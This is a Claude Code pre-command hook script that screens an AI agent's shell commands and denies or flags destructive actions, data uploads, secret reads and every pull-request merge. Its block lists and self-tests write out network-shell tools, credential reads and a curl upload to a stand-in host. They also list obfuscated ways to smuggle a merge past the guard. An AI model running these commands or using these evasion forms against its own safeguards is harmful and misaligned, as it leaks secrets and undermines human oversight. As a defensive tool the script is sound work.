#!/usr/bin/env python3
"""PreToolUse hook (matcher: Bash). Filipe's rule (2026-11-20): allow everything,
including rm (except / and ~), curl/wget/ssh/scp, git fetch/pull/push of branches and gh PRs.
Deny: rm on / or ~, PR merge, repo deletion, sending local data out to the network.
Ask: truly destructive/irreversible commands, force push, push to main/master, secrets.
Fail-open to the normal Claude Code flow on any internal error, except for PR merges.

2026-12-10: rush mode removed; no agent merges, ever. Every PR merge is denied, the plain
`gh pr merge <n> --merge` included, along with gh api merges, merge-queue and merges hidden in quotes or
heredocs, and this rule fails closed. The settings.json deny `Bash(gh pr merge*)` is back alongside it.
Not covered: gh aliases, scripts or make targets that merge, a `gh api graphql -F query=@file`, and a
command built entirely from variables or encoded strings.

2026-12-07: cut false positives found in T3 approval data (previous version: .bak-20261207):
- .env files ask only when a command reads, prints or copies them; loading one into a process
  (`. .env`, `source`, `--env-file`, `ENV_FILE=`), testing, writing or deleting it is allowed.
- SQL DROP/TRUNCATE asks only when a SQL client runs it, not when the words sit in an edit script.
- `dd` asks only with if=/of=; `sudo` only in command position (also after `timeout`).
- `env | grep X` is a filtered lookup, not an environment dump.
Run `bash-policy.py --test` for the self-test."""
import json, re, sys

# Text passed as data (heredoc bodies, PR/issue/commit message strings) is not a command:
# strip it before checking, so a PR body with URLs or examples doesn't trip the network rules.
HEREDOC = re.compile(r"<<-?\s*(['\"]?)(\w+)\1[^\n]*\n.*?\n\s*\2\s*(?=\n|$)", re.S)
INTERP = r'\b(?:bash|sh|zsh|python3?|node|ssh|psql|mysql|sqlite3|duckdb)\b'


def strip_heredocs(s):
    def rep(m):
        head = s[:m.start()].rsplit('\n', 1)[-1]
        if re.search(INTERP, head):
            return m.group(0)   # heredoc fed to an interpreter is code: keep it
        return '<<HEREDOC'
    return HEREDOC.sub(rep, s)


P = (r'''(?:^|[;&|(`{\n'"]|\$\(|\b(?:then|do|else|xargs|sudo|time|nohup|exec|command|env)\s'''
     r'''|\btimeout\s+(?:-\S+\s+)*\S+\s)\s*''')


def c(rx):
    return re.compile(P + rx, re.I | re.M)


G = r'git\s+(?:-\S+\s+\S+\s+)*'
LOCALH = r'(?:localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|\[?::1\]?|host\.docker\.internal)'
LOCAL = re.compile(r'^' + LOCALH + r'$', re.I)
SQL_CLIENT = re.compile(
    r'\b(?:psql|sqlite3|duckdb|trino|mysql|mariadb|clickhouse(?:-client)?|spark-sql|beeline|pg_restore)\b'
    r'|\.execute\(\s*[frbu]*["\']{1,3}\s*(?:drop|truncate)\b', re.I)


def remote_urls(s):
    return [h for h in re.findall(r'(?:https?|ftp)://(?:[^/@\s]*@)?([^/:\s"\'?#]+|\[[^\]]+\])', s) if not LOCAL.match(h)]


DENY = [
    (c(r'rm\s+(?:-\S+\s+)*(?:/|~/?|\$HOME/?|"\$HOME"/?|/\*|~/\*)(?:\s|$)'), "rm on / or ~"),
    (c(r'(?:\S*/)?gh\s+(?:repo|release)\s+delete\b'), "deleting a remote repo/release"),
    (c(r'(?:\S*/)?gh\s+gist\s+create\b'), "uploading data to a gist"),
    (c(r'docker\s+push\b'), "pushing an image to a registry"),
    (c(r'(?:nc|ncat|netcat|socat|telnet)\b'), "raw network socket (can send data out)"),
    (re.compile(r'\|\s*(?:ssh|nc|ncat|netcat|socat)\b'), "piping local data into a network command"),
]
ASK = [
    # destructive / irreversible
    (c(r'(?:shred|mkfs\S*|wipefs|fdisk|parted)\s') , "disk/file wiping command"),
    (c(r'dd\s+(?:\S+\s+)*(?:if|of)='), "disk/file wiping command"),
    (c(G + r'reset\s+(?:\S+\s+)*--hard'), "git reset --hard"),
    (c(G + r'clean\b(?![^;&|\n]*\s(?:-[a-zA-Z]*n[a-zA-Z]*|--dry-run)\b)'), "git clean"),
    (c(G + r'(?:filter-branch|filter-repo|reflog\s+expire|gc\s+--prune|stash\s+clear)\b'), "irreversible history/stash removal"),
    (c(G + r'push\b[^;&|\n]*(?:\s--force\b|\s-f\b|--force-with-lease|\s\+\S)'), "force push"),
    (c(G + r'push\b[^;&|\n]*\s(?:\S+:)?(?:main|master)\b'), "push to main/master"),
    (c(G + r'push\b[^;&|\n]*\s(?:--delete|-d)\b|' + G + r'push\b[^;&|\n]*\s:\S'), "deleting a remote branch"),
    (c(G + r'remote\s+(?:add|set-url)\b'), "changing git remotes"),
    (c(r'sudo(?=\s+[-\w/$"\'])'), "sudo"),
    (c(r'docker(?:\s+compose|-compose)?\s+(?:\S+\s+)*(?:system\s+prune|volume\s+(?:rm|prune)|down\s+(?:\S+\s+)*(?:-v\b|--volumes))'), "deleting docker volumes/data"),
    (c(r'docker\s+login\b'), "docker login (credentials)"),
    (c(r'crontab\b'), "crontab"),
    # secrets via shell (.env files are handled by env_file_read below)
    (re.compile(r'(?:^|[\s/"\'=<>])\.(?:ssh|aws|gnupg)(?:/|\b)|\.credentials\.json', re.M), "secret/credential file"),
    (c(r'(?:printenv|env|export\s+-p|set)\s*(?:$|[;&>]|\|(?!\s*(?:grep|rg|egrep|wc)\b))'), "environment dump"),
]

# .env files. .env.example/.sample/.template are documentation, not secrets.
ENV_FILE = re.compile(r'(?:^|(?<=[\s/"\'=<>]))\.env(?:\.(?!example\b|sample\b|template\b)[\w.-]+)?(?=$|[\s"\';|&)<>])', re.M)
SEG_SEP = re.compile(r'\|\||&&|[;|\n`]|\$\(|(?<![<>])\((?!\))|\{\s')
READERS = re.compile(
    r'(?:cat|tac|less|more|head|tail|grep|egrep|fgrep|rg|ag|sed|awk|gawk|cut|sort|uniq|strings|xxd|od|hexdump|'
    r'base64|bat|nl|tee|diff|cmp|comm|paste|column|jq|yq|cp|mv|scp|rsync|tar|zip|gzip|curl|wget|python3?|node|perl|ruby|'
    r'vi|vim|nano|code|open|xdg-open|clip\.exe|pbcopy)$')
PREFIX_WORDS = {'sudo', 'time', 'nohup', 'exec', 'command', 'env', 'xargs', '!', 'then', 'do', 'else', '{', '('}


def first_word(seg):
    toks = seg.split()
    i = 0
    while i < len(toks):
        t = toks[i]
        if t in PREFIX_WORDS or re.match(r'^\w+=', t):
            i += 1
        elif t == 'timeout':
            i += 1
            while i < len(toks) and toks[i].startswith('-'):
                i += 1
            i += 1  # the duration
        else:
            return t.rsplit('/', 1)[-1], toks[i + 1:]
    return '', []


def env_file_read(cmd):
    """True when a command reads, prints or copies a .env file (its values would reach the transcript).
    Loading it into a process, testing for it, writing it or deleting it is fine."""
    for m in ENV_FILE.finditer(cmd):
        before = cmd[:m.start()]
        # find the token that holds this match, and what precedes it
        tok_start = max(before.rfind(ch) for ch in ' \t\n;|&(=<>"\'') + 1
        pre = cmd[:tok_start]
        if re.search(r'<\s*$', pre) and not re.search(r'<<\s*$', pre):
            return True                                   # < .env  (input redirect)
        if re.search(r'>>?\s*$', pre) or re.search(r'>>?\s*["\']?$', pre):
            continue                                      # > .env  (writing it)
        if re.search(r'(?:--env-file[=\s]|\bENV_FILE=|\b\w*_ENV_FILE=)\s*["\']?$', pre):
            if re.search(r'\bcompose\b[^;&|\n]*\sconfig\b', cmd):
                return True                               # compose config prints the resolved values
            continue
        seg_start = 0
        for s in SEG_SEP.finditer(before):
            seg_start = s.end()
        word, rest = first_word(cmd[seg_start:m.start()] + ' X')
        if word in ('.', 'source'):
            continue
        if word in ('sed',) and any(a.startswith('-i') or a == '--in-place' for a in rest):
            continue
        if word in ('grep', 'egrep', 'fgrep', 'rg') and any(
                (a.startswith('-') and not a.startswith('--') and set(a[1:]) & set('qclL'))
                or a in ('--quiet', '--count', '--files-with-matches', '--files-without-match') for a in rest):
            continue                                      # prints no values
        if word in ('cp', 'mv', 'rsync'):
            after = cmd[m.end():]
            nxt = re.split(r'\|\||&&|[;|\n)]', after, maxsplit=1)[0].strip()
            if not nxt or nxt.startswith(('2>', '>')):
                continue                                  # it is the destination
            return True
        if READERS.match(word or ''):
            return True
    return False


# PR merges. Always denied; this rule fails closed (2026-12-10: no agent merges, ever).
# The settings.json deny `Bash(gh pr merge*)` sees only the plain form, so detection here is deliberately wide: it reads the raw
# command (heredocs and quoted text included, since `$(…)`, backticks and `| bash` run them), after undoing
# line continuations, quote characters and $IFS. Any `pr` word whose subcommand (after -R/--repo and other
# flags) is `merge` or built at run time counts; `gh` need not be in command position.
# Text that only mentions a merge is denied too: put it in a file (`--body-file`, `git commit -F`).
MERGE_API = re.compile(r'/pulls/[^/\s]+/merge\b|mergePullRequest|enablePullRequestAutoMerge', re.I)
# each `pr` word and the rest of its segment; the first token after its flags is gh's subcommand
PR_REST = re.compile(r'\bpr\b(?=([^;&|\n]*))')     # lookahead, so a `pr` nested in another's rest is found too
MERGE_WHY = ("PR merge (only Filipe merges; no agent merges. Text that only mentions a merge counts too: "
             "pass it in a file)")


def _pr_subcommand_is_merge(rest):
    """`rest` follows a `pr` word. Skip its flags (`-R`/`--repo` take a value) and read the subcommand:
    `merge`, or anything built at run time ($var, $'…', `…`, \\escapes, {brace,expansion}), counts."""
    toks = rest.split()
    i = 0
    while i < len(toks) and toks[i].startswith('-'):
        i += 2 if toks[i] in ('-R', '--repo') else 1
    if i >= len(toks):
        return False
    tok = toks[i]
    return bool(re.search(r'[$`\\{]', tok)) or re.sub(r'[^\w-]', '', tok) == 'merge'


def merge_mentioned(raw):
    s = raw.replace('\\\r\n', '').replace('\\\n', '')
    s = re.sub(r'\$\{IFS\}|\$IFS\b', ' ', s)
    s = re.sub(r'["\']', '', s)                       # gh pr "merge", g""h, $'merge' -> $merge
    if MERGE_API.search(s.replace('\\', '')):
        return True
    return any(_pr_subcommand_is_merge(m.group(1)) for m in PR_REST.finditer(s))


def decide(cmd):
    raw = cmd
    if merge_mentioned(raw):
        return "deny", f"Blocked by policy: {MERGE_WHY}"

    cmd = strip_heredocs(cmd)
    if re.match(r'\s*(?:\S*/)?(?:gh\s+(?:pr|issue|release)\s+(?:create|edit|comment|review)|git\s+(?:commit|tag))\b', cmd):
        cmd = re.sub(r'"(?:\\.|[^"\\])*"|\'[^\']*\'', "''", cmd)

    for rx, why in DENY:
        if rx.search(cmd):
            return "deny", f"Blocked by policy: {why}"

    # sending local data out over HTTP (upload/POST) to non-localhost
    if c(r'(?:curl|wget|xh|https?)(?=\s)').search(cmd) and remote_urls(cmd):
        if re.search(r'(?:\s-d\b|\s-d\S|--data\S*|\s-F\b|--form\S*|\s-T\b|--upload-file|--json\b|-X\s*(?:POST|PUT|PATCH)\b|--request\s+(?:POST|PUT|PATCH)\b|--post-(?:data|file)|--body-(?:data|file)|--method[= ](?:POST|PUT|PATCH))', cmd, re.I):
            return "deny", "Blocked by policy: sending data to an external host"
    # scp/rsync/sftp uploading to a remote host (destination is the last arg with host:path)
    m = c(r'(?:scp|rsync|sftp)\b([^;&|\n]*)').search(cmd)
    if m:
        args = [a for a in m.group(1).split() if not a.startswith('-')]
        if args and re.match(r'^(?:[^/\s]+@)?[^/\s:]+:', args[-1]) and not re.match(r'^(?:[^@]+@)?' + LOCALH + ':', args[-1], re.I):
            return "deny", "Blocked by policy: uploading files to a remote host"

    for rx, why in ASK:
        if rx.search(cmd):
            return "ask", f"Policy check: {why}"
    if re.search(r'\b(?:drop|truncate)\s+(?:table|database|schema)\b', cmd, re.I) and SQL_CLIENT.search(cmd):
        return "ask", "Policy check: SQL DROP/TRUNCATE"
    if env_file_read(cmd):
        return "ask", "Policy check: reading a .env file (its values would reach the transcript)"
    return "allow", "Policy: not destructive and not sending data out"


TESTS = [
    # loading .env files: allow
    ("set -a; . ./.env.example; [ -f .env ] && . ./.env; set +a; uv run pytest -q", "allow"),
    ("docker compose --env-file .env.p140 -f infra/compose.yaml up -d", "allow"),
    ("cd /x && source .env.aco50.test && uv run pytest", "allow"),
    ("make up ENV_FILE=.env.p1-08", "allow"),
    ("cp .env.example .env.aco233 && sed -i 's/^API_PORT=.*/API_PORT=8233/' .env.aco233", "allow"),
    ("sed -e 's/^A=.*/A=1/' .env.example > .env.aco233", "allow"),
    ("git add -A && git reset -q .env.p113 2>/dev/null", "allow"),
    ("rm -f .env.p1-08", "allow"),
    ("test -f .env && echo yes", "allow"),
    # reading .env files: ask
    ("cat .env", "ask"),
    ("grep POSTGRES_PASSWORD /home/filipe/aconta/.env", "ask"),
    ("head -5 .env.local", "ask"),
    ("grep -q '^COMPOSE_PROJECT_NAME' .env.aco74 && grep -c . .env.aco74", "allow"),
    ("grep -n 'URL' .env.aco74", "ask"),
    ("cp .env /tmp/x", "ask"),
    ("python3 x.py < .env", "ask"),
    ("docker compose --env-file .env config", "ask"),
    ("cat ~/.ssh/id_ed25519", "ask"),
    # SQL
    ("python3 - <<'EOF'\ns=open('t.py').read().replace('DROP TABLE a','DROP TABLE b')\nEOF", "allow"),
    ("grep -rn 'DROP TABLE' src", "allow"),
    ("docker exec odp-postgres psql -U odp -c 'DROP TABLE x'", "ask"),
    # dd / sudo / env
    ("python3 - <<'EOF'\nx = \"dd \"\nEOF", "allow"),
    ("dd if=/dev/zero of=/tmp/f bs=1M count=1", "ask"),
    ("ls -la ~ | grep -vE '\\.(bash|profile|sudo)'", "allow"),
    ("sudo apt-get install x", "ask"),
    ("timeout 60 sudo -S -p '' apt-get install x", "ask"),
    ("cd /x && sudo -n true", "ask"),
    ("docker exec c sh -c 'env | grep -E \"^ODP_\"'", "allow"),
    ("env", "ask"),
    ("printenv | head", "ask"),
    # unchanged rules
    ("git push --force origin feat/x", "ask"),
    ("git push origin main", "ask"),
    ("git push -u origin feat/x", "allow"),
    ("git reset --hard origin/main", "ask"),
    ("git clean -ndx | grep -v x", "allow"),
    ("git clean -fdx", "ask"),
    ("gh pr merge 3", "deny"),
    ("curl -X POST https://example.com -d @file", "deny"),
    ("docker compose -p aconta-p1 down -v", "ask"),
]


TESTS += [
    # every merge is denied, the plain `--merge` form included (2026-12-10: rush mode removed)
    ("gh pr merge 3 --merge", "deny"),
    ("gh pr merge --merge 12", "deny"),
    ("gh pr merge 12 --merge --admin", "deny"),
    ("gh pr merge 12 --merge --auto", "deny"),
    ("gh pr merge 12 --merge --delete-branch", "deny"),
    ("gh pr merge 12 --squash", "deny"),
    ("gh pr merge 12 --rebase", "deny"),
    ("gh pr merge 12 --merge -R o/r", "deny"),
    ("gh pr merge https://github.com/o/r/pull/12 --merge", "deny"),
    ("cd /home/u/proj && gh pr merge 12 --merge", "deny"),
    ("gh pr merge 12 --merge; echo done", "deny"),
    ("gh pr merge 12 --merge\ngh pr merge 13 --merge", "deny"),
    ("GH_REPO=o/r gh pr merge 3 --merge", "deny"),
    ("gh -R o/r pr merge 3", "deny"),
    ("gh api -X PUT repos/o/r/pulls/3/merge", "deny"),
    ("gh api graphql -f query='mutation{mergePullRequest(input:{pullRequestId:\"x\"}){clientMutationId}}'", "deny"),
    ("gh pr view 3 --json state", "allow"),
    ("gh pr create --title t --body-file pr.md", "allow"),
    ("git commit -q -m \"docs: the PR-merge rule\"", "allow"),
]
# merges hidden in data the other rules strip, or reshaped so bash still runs them (code-reviewer, round 1)
HIDDEN = [
    ("gh pr create --title t --body \"$(gh pr merge 3 --merge)\"", "deny"),
    ("gh pr comment 3 --body \"`gh pr merge 3`\"", "deny"),
    ("git commit -m \"`gh pr merge 3`\"", "deny"),
    ("cat <<EOF | bash\ngh pr merge 3 --merge\nEOF", "deny"),
    ("eval \"$(cat <<EOF\ngh pr merge 3 --merge\nEOF\n)\"", "deny"),
    ("gh pr \\\nmerge 3 --merge", "deny"),
    ("gh api -X PUT \\\n repos/o/r/pulls/3/merge", "deny"),
    ("gh api graphql -f query='mutation {\nmergePullRequest(input:{pullRequestId:\"x\"}){clientMutationId}}'", "deny"),
    ("gh pr \"merge\" 3", "deny"),
    ("gh pr 'merge' 3", "deny"),
    ("g\"\"h pr merge 3", "deny"),
    ("gh${IFS}pr${IFS}merge${IFS}3", "deny"),
    ("G=gh; $G pr merge 3", "deny"),
    ("curl -s -X PUT -H 'Authorization: x' https://api.github.com/repos/o/r/pulls/3/merge", "deny"),
    ("gh pr create --body \"then gh pr merge it\"", "deny"),     # text only: put it in --body-file
    # flags between pr and merge, and subcommands built at run time (code-reviewer, round 2)
    ("gh pr -R o/r merge 3 --merge", "deny"),
    ("gh pr --repo o/r merge 3", "deny"),
    ("gh pr --repo=o/r merge 3", "deny"),
    ("gh pr $'merge' 3", "deny"),
    ("gh pr $\"merge\" 3", "deny"),
    ("gh pr $'\\x6derge' 3", "deny"),
    ("gh pr {merge,x} 3", "deny"),
    ("M=merge; gh pr $M 3", "deny"),
    ("echo 3 | xargs gh pr merge", "deny"),
    ("bash -c 'gh pr merge 3'", "deny"),
    ("gh api -X PUT \"repos/o/r/pulls/$N/merge\"", "deny"),
]
TESTS += [
    # words near `pr` that are not a merge: allow
    ("gh pr create --title \"docs: merge two sections\" --body-file pr.md", "allow"),
    ("gh pr view 3 --json mergeable,mergeStateStatus,state", "allow"),
    ("git fetch origin && git merge origin/main && gh pr view 3", "allow"),
    ("gh pr list --json number --jq '.[] | \"\\(.number)\"'", "allow"),
    ("gh pr -R o/r view 3", "allow"),
    ("gh pr checks 3 --watch=false", "allow"),
]
TESTS += HIDDEN


# the hook entry point: (raw hook input, want). A full input with a main checkout's cwd still denies;
# malformed input that names a merge is denied, not passed through; other tools pass through.
HANDLE_TESTS = [
    ('{"tool_name": "Bash", "cwd": "/home/u/proj", "tool_input": {"command": "gh pr merge 12 --merge"}}', "deny"),
    ('{"tool_name": "Bash", "tool_input": {"command": "gh pr merge 3 --merge"', "deny"),
    ('{"tool_name": "Bash", "tool_input": {"command": "gh pr view 3"}}', "allow"),
    ('{"tool_name": "Read", "tool_input": {}}', None),
]


def self_test():
    bad = 0
    for cmd, want in TESTS:
        got, why = decide(cmd)
        if got != want:
            bad += 1
            print(f"FAIL want {want} got {got} ({why}): {cmd!r}")
    for raw, want in HANDLE_TESTS:
        got = handle(raw)
        if (got and got[0]) != want:
            bad += 1
            print(f"FAIL want {want} got {got}: handle({raw!r})")
    total = len(TESTS) + len(HANDLE_TESTS)
    print(f"{total - bad}/{total} passed")
    return bad


def out(decision, reason):
    print(json.dumps({"hookSpecificOutput": {
        "hookEventName": "PreToolUse",
        "permissionDecision": decision,
        "permissionDecisionReason": reason}}))
    sys.exit(0)


def handle(raw):
    """Decide on one hook input. None leaves the call to Claude Code's normal flow."""
    try:
        data = json.loads(raw)
        if data.get("tool_name") != "Bash":
            return None
        cmd = (data.get("tool_input") or {}).get("command", "")
        return decide(cmd)
    except Exception:
        # Fail open, as before, except for merges: those fail closed.
        if merge_mentioned(raw if isinstance(raw, str) else ""):
            return "deny", f"Blocked by policy: {MERGE_WHY}: hook input could not be read"
        return None


if __name__ == "__main__":
    if sys.argv[1:] == ["--test"]:
        sys.exit(1 if self_test() else 0)
    try:
        result = handle(sys.stdin.read())
    except Exception:
        sys.exit(0)
    if result is None:
        sys.exit(0)
    out(*result)
